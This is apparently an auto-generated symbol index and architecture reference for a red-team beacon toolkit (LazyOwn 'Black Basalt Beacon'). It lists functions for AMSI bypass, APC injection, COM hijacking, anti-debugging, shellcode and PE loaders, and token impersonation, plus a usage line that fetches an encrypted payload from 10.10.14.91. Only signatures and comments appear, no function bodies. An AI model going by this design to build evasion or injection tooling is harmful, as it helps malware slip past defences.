31, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 30, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 44, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 57, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Solo símbolos que SÍ están en g_symbol_table estándar", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 29, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}, {"id": "loader.c", "kind": "module", "label": "loader.c", "language": "c", "sha256": "958a601ac12e56b9", "symbol_count": 52, "symbols": [{"kind": "struct", "line": 40, "name": "_BASE_RELOCATION_ENTRY"}, {"kind": "struct", "line": 52, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS MANUALES ================================", "kind": "struct", "line": 35, "name": "DATA"}, {"kind": "type_alias", "line": 39, "name": "12", "signature": "typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;"}, {"kind": "type_alias", "line": 44, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)", "kind": "type_alias", "line": 51, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"kind": "type_alias", "line": 57, "name": "HCRYPTPROV", "signature": "typedef ULONG_PTR HCRYPTPROV;"}, {"kind": "type_alias", "line": 59, "name": "HCRYPTHASH", "signature": "typedef ULONG_PTR HCRYPTHASH;"}, {"kind": "type_alias", "line": 60, "name": "HCRYPTKEY", "signature": "typedef ULONG_PTR HCRYPTKEY;"}, {"kind": "type_alias", "line": 61, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 62, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 63, "name": "INTERNET_PORT", "signature": "typedef WORD INTERNET_PORT;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 92, "name": "my_stricmp", "signature": "static int my_stricmp(const char *s1, const char *s2)"}, {"kind": "function", "line": 105, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 113, "name": "my_strcpy", "signature": "static void my_strcpy(char* dst, const char* src)"}, {"kind": "function", "line": 118, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 127, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      char* host, int* port, ch..."}, {"doc": "================================ HOOKS ================================", "kind": "function", "line": 171, "name": "hookGetCommandLineW", "signature": "LPWSTR hookGetCommandLineW()"}, {"kind": "function", "line": 172, "name": "hookGetCommandLineA", "signature": "LPSTR hookGetCommandLineA()"}, {"kind": "function", "line": 173, "name": "hook__p___argv", "signature": "char*** __cdecl hook__p___argv(void)"}, {"kind": "function", "line": 174, "name": "hook__p___wargv", "signature": "wchar_t*** __cdecl hook__p___wargv(void)"}, {"kind": "function", "line": 175, "name": "hook__p___argc", "signature": "int* __cdecl hook__p___argc(void)"}, {"kind": "function", "line": 177, "name": "hook__wgetmainargs", "signature": "int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 183, "name": "hook__getmainargs", "signature": "int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)"}, {"kind": "function", "line": 189, "name": "hookexit", "signature": "int __cdecl hookexit(int status)"}, {"kind": "function", "line": 200, "name": "hookExitProcess", "signature": "void __stdcall hookExitProcess(UINT statuscode)"}, {"doc": "================================ MASCARADA ================================", "kind": "function", "line": 207, "name": "masqueradeCmdline", "signature": "void masqueradeCmdline()"}, {"doc": "================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================", "kind": "function", "line": 304, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 316, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 326, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 383, "name": "my_stricmp", "signature": "my_stricmp(func_name, \"exit\") == 0 ||\n                    my_stricmp(func_name, \"_Exit\") == 0 ||\n..."}, {"kind": "function", "line": 404, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 410, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ DESCARGA ================================", "kind": "function", "line": 508, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ AES DECRYPT ================================", "kind": "function", "line": 701, "name": "DecryptAES", "signature": "void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)"}, {"doc": "================================ FUNCIÓN PRINCIPAL BOF ================================", "kind": "function", "line": 770, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include \"beacon.h\" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 29, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 30, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 47, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 50, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 65, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 66, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 67, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 68, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 70, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 71, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 72, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 73, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 74, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 75, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 76, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "loader2.c", "kind": "module", "label": "loader2.c", "language": "c", "sha256": "5043cfb5fa13a962", "symbol_count": 17, "symbols": [{"doc": "=============== SAFE MEMORY VALIDATION ===============", "kind": "function", "line": 93, "name": "IsMemoryReadableSafe", "signature": "static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)"}, {"doc": "=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============", "kind": "function", "line": 128, "name": "CorrectedAPCBasedInjection", "signature": "static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)"}, {"doc": "=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============", "kind": "function", "line": 226, "name": "FunctionalCOMHijack", "signature": "static BOOLEAN FunctionalCOMHijack()"}, {"doc": "=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============", "kind": "function", "line": 319, "name": "EnhancedVectoredExceptionHandler", "signature": "static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)"}, {"doc": "=============== ENHANCED AMSI BYPASS ===============", "kind": "function", "line": 379, "name": "EnhancedAMSIBypass", "signature": "static BOOLEAN EnhancedAMSIBypass()"}, {"doc": "=============== ENHANCED MEMORY FLUCTUATION ===============", "kind": "function", "line": 421, "name": "EnhancedMemoryFluctuationWithAdvancedVEH", "signature": "static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()"}, {"doc": "=============== MAIN APPLICATION - FULLY CORRECTED ===============", "kind": "function", "line": 477, "name": "main", "signature": "int main(int argc, char* argv[])"}, {"kind": "macro", "line": 25, "name": "APC_TARGET_DLL", "signature": "#define APC_TARGET_DLL"}, {"kind": "macro", "line": 26, "name": "REMOTE_THREADLESS_PORT", "signature": "#define REMOTE_THREADLESS_PORT"}, {"kind": "macro", "line": 27, "name": "TRIGGER_FILE", "signature": "#define TRIGGER_FILE"}, {"kind": "macro", "line": 30, "name": "MALICIOUS_CLSID", "signature": "#define MALICIOUS_CLSID"}, {"kind": "macro", "line": 31, "name": "MALICIOUS_INTERFACE_IID", "signature": "#define MALICIOUS_INTERFACE_IID"}, {"kind": "macro", "line": 32, "name": "REGISTRY_KEY_SOFTWARE_CLASSES", "signature": "#define REGISTRY_KEY_SOFTWARE_CLASSES"}, {"kind": "macro", "line": 33, "name": "TRIGGER_CLASS", "signature": "#define TRIGGER_CLASS"}, {"kind": "macro", "line": 36, "name": "VEH_EXCEPTION_CODE", "signature": "#define VEH_EXCEPTION_CODE"}, {"kind": "macro", "line": 37, "name": "VEH_NONCONTINUABLE", "signature": "#define VEH_NONCONTINUABLE"}, {"kind": "macro", "line": 38, "name": "VEH_SINGLE_STEP", "signature": "#define VEH_SINGLE_STEP"}]}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "id": "loader_fluc.c", "kind": "module", "label": "loader_fluc.c", "language": "c", "sha256": "011ef22bfb5c70f8", "symbol_count": 78, "symbols": [{"kind": "struct", "line": 36, "name": "_MODULEINFO"}, {"doc": "================================ TIPOS ================================", "kind": "struct", "line": 77, "name": "DATA"}, {"kind": "struct", "line": 78, "name": "SLEEP_HOOK"}, {"kind": "struct", "line": 79, "name": "FLUX_CTX"}, {"doc": "================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================", "kind": "type_alias", "line": 8, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 9, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 10, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 11, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 12, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 13, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 14, "name": "LPCWSTR", "signature": "typedef const wchar_t* LPCWSTR;"}, {"kind": "type_alias", "line": 15, "name": "LPWSTR", "signature": "typedef wchar_t* LPWSTR;"}, {"kind": "type_alias", "line": 16, "name": "LPCSTR", "signature": "typedef const char* LPCSTR;"}, {"kind": "type_alias", "line": 17, "name": "LPSTR", "signature": "typedef char* LPSTR;"}, {"kind": "type_alias", "line": 18, "name": "LONG", "signature": "typedef long LONG;"}, {"kind": "type_alias", "line": 19, "name": "DWORD", "signature": "typedef unsigned long DWORD;"}, {"kind": "type_alias", "line": 20, "name": "WORD", "signature": "typedef unsigned short WORD;"}, {"kind": "type_alias", "line": 21, "name": "LPVOID", "signature": "typedef void* LPVOID;"}, {"kind": "type_alias", "line": 22, "name": "HANDLE", "signature": "typedef void* HANDLE;"}, {"kind": "type_alias", "line": 23, "name": "BOOL", "signature": "typedef int BOOL;"}, {"kind": "type_alias", "line": 24, "name": "UINT", "signature": "typedef unsigned int UINT;"}, {"kind": "type_alias", "line": 25, "name": "DWORD_PTR", "signature": "typedef unsigned long long DWORD_PTR;"}, {"kind": "type_alias", "line": 26, "name": "LPDWORD", "signature": "typedef DWORD* LPDWORD;"}, {"kind": "type_alias", "line": 27, "name": "LPBYTE", "signature": "typedef BYTE* LPBYTE;"}, {"kind": "type_alias", "line": 28, "name": "LPCVOID", "signature": "typedef const void* LPCVOID;"}, {"kind": "type_alias", "line": 29, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"kind": "type_alias", "line": 30, "name": "HCRYPTPROV", "signature": "typedef void* HCRYPTPROV;"}, {"kind": "type_alias", "line": 31, "name": "HCRYPTHASH", "signature": "typedef void* HCRYPTHASH;"}, {"kind": "type_alias", "line": 32, "name": "HCRYPTKEY", "signature": "typedef void* HCRYPTKEY;"}, {"kind": "type_alias", "line": 33, "name": "NTSTATUS", "signature": "typedef ULONG NTSTATUS;"}, {"kind": "type_alias", "line": 34, "name": "ALG_ID", "signature": "typedef WORD ALG_ID;"}, {"kind": "type_alias", "line": 35, "name": "LPDWORD_PTR", "signature": "typedef DWORD_PTR* LPDWORD_PTR;"}, {"kind": "type_alias", "line": 36, "name": "lpBaseOfDll", "signature": "typedef struct _MODULEINFO { LPVOID lpBaseOfDll;"}, {"doc": "================================ AUX CRT-FREE ================================", "kind": "function", "line": 92, "name": "my_memcpy", "signature": "static void* my_memcpy(void* d, const void* s, SIZE_T n)"}, {"kind": "function", "line": 93, "name": "my_stricmp", "signature": "static int my_stricmp(const char* a, const char* b)"}, {"doc": "================================ VEH ================================", "kind": "function", "line": 98, "name": "VEH", "signature": "static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)"}, {"doc": "================================ TRAMPOLÍN + HOOK SLEEP ================================", "kind": "function", "line": 122, "name": "InstallHook", "signature": "static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)"}, {"kind": "function", "line": 137, "name": "RemoveHook", "signature": "static void RemoveHook(BYTE* target, BYTE* backup)"}, {"kind": "function", "line": 144, "name": "HookedSleep", "signature": "static void WINAPI HookedSleep(DWORD ms)"}, {"doc": "================================ PE LOADER (YA LO TENÍAS) ================================", "kind": "function", "line": 173, "name": "GetNTHeaders", "signature": "char* GetNTHeaders(char* pe_buffer)"}, {"kind": "function", "line": 184, "name": "GetPEDirectory", "signature": "IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)"}, {"kind": "function", "line": 193, "name": "RepairIAT", "signature": "BOOL RepairIAT(PVOID modulePtr)"}, {"kind": "function", "line": 243, "name": "RunPE", "signature": "DWORD WINAPI RunPE(LPVOID lpParameter)"}, {"kind": "function", "line": 249, "name": "PELoader", "signature": "void PELoader(char* data, DWORD datasize)"}, {"doc": "================================ AES DECRYPT (YA LO TENÍAS) ================================", "kind": "function", "line": 361, "name": "DecryptAES", "signature": "void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)"}, {"doc": "================================ DOWNLOAD (YA LO TENÍAS) ================================", "kind": "function", "line": 405, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ PARSER ARGS ================================", "kind": "function", "line": 494, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO..."}, {"doc": "================================ GO ================================", "kind": "function", "line": 523, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS (BOF) ================================", "kind": "variable", "line": 57, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 58, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 59, "name": "__imp_VirtualAlloc", "signature": "extern PVOID __imp_VirtualAlloc;"}, {"kind": "variable", "line": 60, "name": "__imp_VirtualFree", "signature": "extern PVOID __imp_VirtualFree;"}, {"kind": "variable", "line": 61, "name": "__imp_VirtualProtect", "signature": "extern PVOID __imp_VirtualProtect;"}, {"kind": "variable", "line": 62, "name": "__imp_Sleep", "signature": "extern PVOID __imp_Sleep;"}, {"kind": "variable", "line": 63, "name": "__imp_CreateThread", "signature": "extern PVOID __imp_CreateThread;"}, {"kind": "variable", "line": 64, "name": "__imp_WaitForSingleObject", "signature": "extern PVOID __imp_WaitForSingleObject;"}, {"kind": "variable", "line": 65, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 66, "name": "__imp_MultiByteToWideChar", "signature": "extern PVOID __imp_MultiByteToWideChar;"}, {"kind": "variable", "line": 67, "name": "__imp_WideCharToMultiByte", "signature": "extern PVOID __imp_WideCharToMultiByte;"}, {"kind": "variable", "line": 68, "name": "__imp_LocalAlloc", "signature": "extern PVOID __imp_LocalAlloc;"}, {"kind": "variable", "line": 69, "name": "__imp_LocalFree", "signature": "extern PVOID __imp_LocalFree;"}, {"kind": "variable", "line": 70, "name": "__imp_RtlZeroMemory", "signature": "extern PVOID __imp_RtlZeroMemory;"}, {"kind": "variable", "line": 71, "name": "__imp_RtlCopyMemory", "signature": "extern PVOID __imp_RtlCopyMemory;"}, {"kind": "variable", "line": 72, "name": "__imp_GetCurrentProcess", "signature": "extern PVOID __imp_GetCurrentProcess;"}, {"kind": "macro", "line": 1, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 38, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 39, "name": "NtCurrentProcess", "signature": "#define NtCurrentProcess()"}, {"kind": "macro", "line": 41, "name": "PROV_RSA_AES", "signature": "#define PROV_RSA_AES"}, {"kind": "macro", "line": 42, "name": "CRYPT_VERIFYCONTEXT", "signature": "#define CRYPT_VERIFYCONTEXT"}, {"kind": "macro", "line": 43, "name": "CALG_SHA_256", "signature": "#define CALG_SHA_256"}, {"kind": "macro", "line": 44, "name": "CALG_AES_256", "signature": "#define CALG_AES_256"}, {"kind": "macro", "line": 46, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 47, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 48, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 49, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 50, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 51, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 52, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "shellcodeloader.c", "kind": "module", "label": "shellcodeloader.c", "language": "c", "sha256": "dec0887a2c468da8", "symbol_count": 38, "symbols": [{"kind": "struct", "line": 51, "name": "_CLIENT_ID"}, {"kind": "struct", "line": 56, "name": "_UNICODE_STRING"}, {"kind": "struct", "line": 62, "name": "_OBJECT_ATTRIBUTES"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "struct", "line": 83, "name": "_PEB_LDR_DATA"}, {"kind": "struct", "line": 89, "name": "_LDR_MODULE"}, {"kind": "struct", "line": 105, "name": "_PEB"}, {"doc": "================================ DESCARGA (reutilizada de tu loader) ================================", "kind": "struct", "line": 255, "name": "DATA"}, {"doc": "================================ TIPOS NECESARIOS ================================", "kind": "type_alias", "line": 46, "name": "NTSTATUS", "signature": "typedef LONG NTSTATUS;"}, {"doc": "ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif", "kind": "type_alias", "line": 50, "name": "UniqueProcess", "signature": "typedef struct _CLIENT_ID { PVOID UniqueProcess;"}, {"kind": "type_alias", "line": 55, "name": "Length", "signature": "typedef struct _UNICODE_STRING { USHORT Length;"}, {"kind": "type_alias", "line": 61, "name": "Length", "signature": "typedef struct _OBJECT_ATTRIBUTES { ULONG Length;"}, {"doc": "================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================", "kind": "type_alias", "line": 83, "name": "Reserved1", "signature": "typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];"}, {"kind": "type_alias", "line": 88, "name": "InLoadOrderModuleList", "signature": "typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;"}, {"kind": "type_alias", "line": 104, "name": "Reserved1", "signature": "typedef struct _PEB { BYTE Reserved1[2];"}, {"kind": "type_alias", "line": 259, "name": "HINTERNET", "signature": "typedef void* HINTERNET;"}, {"doc": "================================ FUNCIONES AUXILIARES ================================", "kind": "function", "line": 123, "name": "my_memcpy", "signature": "static void* my_memcpy(void* dst, const void* src, size_t len)"}, {"kind": "function", "line": 130, "name": "my_strlen", "signature": "static int my_strlen(const char* str)"}, {"kind": "function", "line": 136, "name": "my_atoi", "signature": "static int my_atoi(const char* str)"}, {"kind": "function", "line": 145, "name": "ParseArgs", "signature": "static void ParseArgs(const char* args, int alen,\n                      DWORD* pid, char* dll, ch..."}, {"doc": "================================ HASHING FNV-1a ================================", "kind": "function", "line": 185, "name": "HashStringFowlerNollVoVariant1aA", "signature": "ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)"}, {"kind": "function", "line": 194, "name": "HashStringFowlerNollVoVariant1aW", "signature": "ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)"}, {"doc": "================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================", "kind": "function", "line": 206, "name": "_GetModuleHandle", "signature": "HMODULE _GetModuleHandle(ULONG dllHash)"}, {"kind": "function", "line": 223, "name": "_GetProcAddress", "signature": "FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)"}, {"kind": "function", "line": 269, "name": "GetData", "signature": "DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,\n             LPVOID (WINAPI *pVirtua..."}, {"doc": "================================ BÚSQUEDA DE MEMORY HOLE ================================", "kind": "function", "line": 392, "name": "findMemoryHole", "signature": "UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)"}, {"doc": "================================ FUNCIÓN PRINCIPAL ================================", "kind": "function", "line": 419, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "================================ IMPORTS DIRECTOS ================================", "kind": "variable", "line": 40, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 41, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "macro", "line": 33, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 48, "name": "NT_SUCCESS", "signature": "#define NT_SUCCESS(Status)"}, {"kind": "macro", "line": 71, "name": "InitializeObjectAttributes", "signature": "#define InitializeObjectAttributes(p, n, a, r, s)"}, {"kind": "macro", "line": 261, "name": "WINHTTP_ACCESS_TYPE_DEFAULT_PROXY", "signature": "#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY"}, {"kind": "macro", "line": 262, "name": "WINHTTP_NO_PROXY_NAME", "signature": "#define WINHTTP_NO_PROXY_NAME"}, {"kind": "macro", "line": 263, "name": "WINHTTP_NO_PROXY_BYPASS", "signature": "#define WINHTTP_NO_PROXY_BYPASS"}, {"kind": "macro", "line": 264, "name": "WINHTTP_NO_REFERER", "signature": "#define WINHTTP_NO_REFERER"}, {"kind": "macro", "line": 265, "name": "WINHTTP_DEFAULT_ACCEPT_TYPES", "signature": "#define WINHTTP_DEFAULT_ACCEPT_TYPES"}, {"kind": "macro", "line": 266, "name": "WINHTTP_NO_ADDITIONAL_HEADERS", "signature": "#define WINHTTP_NO_ADDITIONAL_HEADERS"}, {"kind": "macro", "line": 267, "name": "WINHTTP_NO_REQUEST_DATA", "signature": "#define WINHTTP_NO_REQUEST_DATA"}]}, {"id": "sudo.c", "kind": "module", "label": "sudo.c", "language": "c", "sha256": "00b6df74e3757a91", "symbol_count": 21, "symbols": [{"kind": "struct", "line": 33, "name": "tagPROCESSENTRY32"}, {"kind": "struct", "line": 265, "name": "tagPROCESSENTRY32"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 32, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"doc": "define TH32CS_SNAPPROCESS 0x00000002", "kind": "type_alias", "line": 264, "name": "dwSize", "signature": "typedef struct tagPROCESSENTRY32 { DWORD dwSize;"}, {"kind": "function", "line": 46, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 59, "name": "go", "signature": "void go(char *args, int alen)"}, {"kind": "function", "line": 278, "name": "my_stricmp", "signature": "static int my_stricmp(const char* s1, const char* s2)"}, {"kind": "function", "line": 291, "name": "go", "signature": "void go(char *args, int alen)"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 25, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 26, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 27, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 28, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 29, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"doc": "Símbolos garantizados en g_symbol_table", "kind": "variable", "line": 257, "name": "__imp_LoadLibraryA", "signature": "extern PVOID __imp_LoadLibraryA;"}, {"kind": "variable", "line": 258, "name": "__imp_GetProcAddress", "signature": "extern PVOID __imp_GetProcAddress;"}, {"kind": "variable", "line": 259, "name": "__imp_CloseHandle", "signature": "extern PVOID __imp_CloseHandle;"}, {"kind": "variable", "line": 260, "name": "__imp_ImpersonateLoggedOnUser", "signature": "extern PVOID __imp_ImpersonateLoggedOnUser;"}, {"kind": "variable", "line": 261, "name": "__imp_RevertToSelf", "signature": "extern PVOID __imp_RevertToSelf;"}, {"kind": "macro", "line": 20, "name": "WIN32_LEAN_AND_MEAN", "signature": "#define WIN32_LEAN_AND_MEAN"}, {"kind": "macro", "line": 31, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}, {"kind": "macro", "line": 263, "name": "TH32CS_SNAPPROCESS", "signature": "#define TH32CS_SNAPPROCESS"}]}], "type": "CodePropertyGraph", "version": "1.0"}
```

---

## Architecture Reference

### C (6 files)

#### `getsystem.c`
**Path:** `getsystem.c`

**Functions:**
- `my_stricmp` (line 44) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 57) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 29) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 31)

**Type_Aliases:**
- `dwSize` (line 30) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Solo símbolos que SÍ están en g_symbol_table estándar*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`

#### `loader.c`
**Path:** `loader.c`

**Functions:**
- `my_stricmp` (line 92) `static int my_stricmp(const char *s1, const char *s2)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_memcpy` (line 105) `static void* my_memcpy(void* dst, const void* src, size_t len)`
- `my_strcpy` (line 113) `static void my_strcpy(char* dst, const char* src)`
- `my_atoi` (line 118) `static int my_atoi(const char* str)`
- `ParseArgs` (line 127) `static void ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...`
- `hookGetCommandLineW` (line 171) `LPWSTR hookGetCommandLineW()` - *================================ HOOKS ================================*
- `hookGetCommandLineA` (line 172) `LPSTR hookGetCommandLineA()`
